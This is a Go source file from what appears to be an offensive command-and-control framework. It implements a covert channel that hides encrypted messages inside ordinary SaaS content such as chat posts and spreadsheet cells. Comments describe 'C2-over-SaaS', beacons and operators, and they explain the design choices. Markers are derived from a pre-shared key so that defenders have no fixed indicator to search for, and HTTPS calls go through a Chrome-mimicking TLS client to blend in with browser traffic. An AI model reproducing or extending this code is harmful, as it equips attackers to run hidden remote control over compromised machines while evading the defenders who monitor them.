package lots

import (
	"bytes"
	"context"
	"encoding/json"
	"errors"
	"fmt"
	"io"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"time"

	"internal/sync-mesh/pkg/keyderiv"
	"internal/sync-mesh/pkg/transport"
)

// fetchLimit caps how much of any SaaS response we read, so a hostile or
// misconfigured endpoint cannot exhaust memory.
const fetchLimit = 1 << 20

// Markers bracket a sealed token embedded anywhere inside otherwise innocuous
// SaaS content, so a message can hide among normal chat/prose/cells. They match
// the dead-drop cascade's convention (pkg/discovery), keeping the on-the-wire
// footprint consistent across channels.
//
// The markers are ALWAYS PSK-derived (see markersFor / lotsMarkerLabel). There
// is deliberately NO static-marker fallback: the old fixed "[rd]"/"[/rd]"
// literal was a static, cross-deployment IOC a defender could grep for across
// every trusted-site channel (blueprint Sprint 0.4). Without a PSK there is no
// marker to derive, so the channel is disabled rather than exposing a constant.
const lotsMarkerLabel = "lots-marker"

// errNoPSK is returned by a channel built without a PSK. LoTS carries no
// static-marker fallback, so a keyless channel refuses to Send/Recv rather than
// stamping a fixed marker onto SaaS content.
var errNoPSK = errors.New("lots: channel disabled — a PSK is required (no static-marker fallback)")

// markerRegexp builds the extraction pattern for a marker pair: the open/close
// literals bracketing a base64 (whitespace-tolerant) token body.
func markerRegexp(open, close string) *regexp.Regexp {
	return regexp.MustCompile(regexp.QuoteMeta(open) + `([A-Za-z0-9+/=\s]+?)` + regexp.QuoteMeta(close))
}

// markersFor returns the PSK-derived marker pair and matching pattern. The
// markers come from keyderiv.Marker (shared lotsMarkerLabel), identical to the
// tag the dead-drop cascade derives, so a deployment presents one consistent,
// non-static marker across both its SaaS (this package) and trusted-site
// (pkg/discovery) footprints. An empty PSK yields no markers (pat == nil) and
// disables the channel — there is no static fallback.
func markersFor(psk string) (open, close string, pat *regexp.Regexp) {
	if psk == "" {
		return "", "", nil
	}
	open, close = keyderiv.Marker(psk, lotsMarkerLabel)
	return open, close, markerRegexp(open, close)
}

// Backend is a trusted-site message relay: Post writes one content string,
// Read returns recent content strings. Backends deal only in opaque text; all
// encryption and framing lives in Channel, so a backend never sees plaintext.
type Backend interface {
	Name() string
	Post(ctx context.Context, content string) error
	Read(ctx context.Context) ([]string, error)
}

// Channel layers PSK encryption and marker framing over a Backend. Send seals a
// payload and posts it; Recv reads recent content, extracts marked tokens, and
// returns every one that decrypts under the channel key (foreign or unrelated
// content is silently skipped).
type Channel struct {
	backend  Backend
	sealer   *Sealer
	mOpen    string
	mClose   string
	mPattern *regexp.Regexp
}

// NewChannel binds a backend to a PSK-derived sealer and PSK-derived marker.
// With an empty PSK the channel is disabled (mPattern == nil): Send/Recv refuse
// rather than emit a static marker (blueprint Sprint 0.4).
func NewChannel(backend Backend, psk string) *Channel {
	open, close, pat := markersFor(psk)
	return &Channel{backend: backend, sealer: NewSealer(psk), mOpen: open, mClose: close, mPattern: pat}
}

// Name reports the underlying backend's channel label.
func (c *Channel) Name() string { return c.backend.Name() }

// Enabled reports whether the channel has a PSK-derived marker. A channel built
// without a PSK is disabled — LoTS has no static-marker fallback, so callers
// should skip starting a beacon/operator on a disabled channel.
func (c *Channel) Enabled() bool { return c.mPattern != nil }

// wrap frames a sealed token in this channel's markers for posting.
func (c *Channel) wrap(token string) string { return c.mOpen + token + c.mClose }

// extract pulls every marked token out of a raw content string using this
// channel's marker pattern, stripping whitespace the SaaS rendering may have
// injected inside the markers.
func (c *Channel) extract(content string) []string {
	var toks []string
	for _, m := range c.mPattern.FindAllStringSubmatch(content, -1) {
		toks = append(toks, strings.Join(strings.Fields(m[1]), ""))
	}
	return toks
}

// Send seals payload and posts it as a single framed message. A channel built
// without a PSK is disabled and returns errNoPSK.
func (c *Channel) Send(ctx context.Context, payload []byte) error {
	if c.mPattern == nil {
		return errNoPSK
	}
	token, err := c.sealer.Seal(payload)
	if err != nil {
		return err
	}
	return c.backend.Post(ctx, c.wrap(token))
}

// Recv reads recent content and returns every payload that decrypts under the
// channel key. Order follows the backend's returned content then marker order.
func (c *Channel) Recv(ctx context.Context) ([][]byte, error) {
	if c.mPattern == nil {
		return nil, errNoPSK
	}
	contents, err := c.backend.Read(ctx)
	if err != nil {
		return nil, err
	}
	var out [][]byte
	for _, content := range contents {
		for _, tok := range c.extract(content) {
			if plain, err := c.sealer.Open(tok); err == nil {
				out = append(out, plain)
			}
		}
	}
	return out, nil
}

// --------------------------------------------------------------------------
// Shared HTTP plumbing for the REST-based backends
// --------------------------------------------------------------------------

// apiClient returns an HTTP client for a SaaS base URL. https targets go through
// the Chrome-mimicking uTLS RoundTripper (blueprint Module F) so C2-over-SaaS
// calls carry the same browser fingerprint as the rest of the mesh; plain http
// (used only by the offline test servers) falls back to the stdlib client.
func apiClient(baseURL string, timeout time.Duration) *http.Client {
	if u, err := url.Parse(baseURL); err == nil && u.Scheme == "https" {
		return transport.NewUTLSRoundTripper(u.Hostname()).StdClient(timeout)
	}
	return &http.Client{Timeout: timeout}
}

// NewHTTPClient is the exported form of this package's HTTP plumbing, for
// callers elsewhere in the tree that must present the same browser handshake
// the rest of the mesh does. It exists because the fingerprint requirement is
// only a requirement if it can be asserted: with the constructor unexported, a
// caller outside this package can neither reach the uTLS client nor prove in a
// test that it did. Nothing about it is channel-specific — baseURL only decides
// https (uTLS) against plain http (stdlib, for test servers).
//
// It differs from apiClient in exactly one way: certificate verification is ON.
// apiClient's default-off comes from the paths it was written for (self-signed
// peer certificates, payloads separately encrypted under a PSK), and neither
// clause holds for a caller that fetches a secret from a public API whose
// certificate a real CA signed, with the TLS session the only thing protecting
// the response body. Chrome, whose handshake this mimics, verifies — so the
// verification makes the mimicry more faithful rather than trading against it.
func NewHTTPClient(baseURL string, timeout time.Duration) *http.Client {
	c := apiClient(baseURL, timeout)
	if rt, ok := c.Transport.(*transport.UTLSRoundTripper); ok {
		rt.SetVerifyCertificates(nil) // nil: the host's own trust store
	}
	return c
}

// clientFor returns the backend's explicit client if set, otherwise a default
// one derived from baseURL. This lets tests inject an httptest client and lets
// operators front a backend through a CDN (see cdn.go) while construction stays
// zero-config in the common case.
func clientFor(c *http.Client, baseURL string) *http.Client {
	if c != nil {
		return c
	}
	return apiClient(baseURL, 20*time.Second)
}

// doJSON performs a JSON request. If body is non-nil it is marshalled and sent
// with a JSON Content-Type; if out is non-nil the (length-capped) response body
// is unmarshalled into it. Non-2xx responses are returned as errors carrying a
// short body snippet for diagnosis.
func doJSON(ctx context.Context, client *http.Client, method, rawURL string, headers map[string]string, body, out any) error {
	var reqBody io.Reader
	if body != nil {
		buf, err := json.Marshal(body)
		if err != nil {
			return err
		}
		reqBody = bytes.NewReader(buf)
	}
	req, err := http.NewRequestWithContext(ctx, method, rawURL, reqBody)
	if err != nil {
		return err
	}
	if body != nil {
		req.Header.Set("Content-Type", "application/json")
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := client.Do(req)
	if err != nil {
		return err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, fetchLimit))
	if err != nil {
		return err
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return fmt.Errorf("%s %s: status %d: %s", method, rawURL, resp.StatusCode, snippet(data))
	}
	if out != nil {
		if err := json.Unmarshal(data, out); err != nil {
			return fmt.Errorf("%s %s: decode response: %w", method, rawURL, err)
		}
	}
	return nil
}

// doRaw performs a request with a raw (non-JSON) body and returns the capped
// response body. Used by the Microsoft Graph backend for file upload/download.
func doRaw(ctx context.Context, client *http.Client, method, rawURL, contentType string, body io.Reader, headers map[string]string) ([]byte, error) {
	req, err := http.NewRequestWithContext(ctx, method, rawURL, body)
	if err != nil {
		return nil, err
	}
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	resp, err := client.Do(req)
	if err != nil {
		return nil, err
	}
	defer resp.Body.Close()
	data, err := io.ReadAll(io.LimitReader(resp.Body, fetchLimit))
	if err != nil {
		return nil, err
	}
	if resp.StatusCode < 200 || resp.StatusCode >= 300 {
		return nil, fmt.Errorf("%s %s: status %d: %s", method, rawURL, resp.StatusCode, snippet(data))
	}
	return data, nil
}

func snippet(b []byte) string {
	const max = 160
	s := strings.TrimSpace(string(b))
	if len(s) > max {
		return s[:max] + "…"
	}
	return s
}

// bearer builds an Authorization header map for the given OAuth/bot token,
// optionally merged with extra headers.
func bearer(token string, extra map[string]string) map[string]string {
	h := map[string]string{"Authorization": "Bearer " + token}
	for k, v := range extra {
		h[k] = v
	}
	return h
}
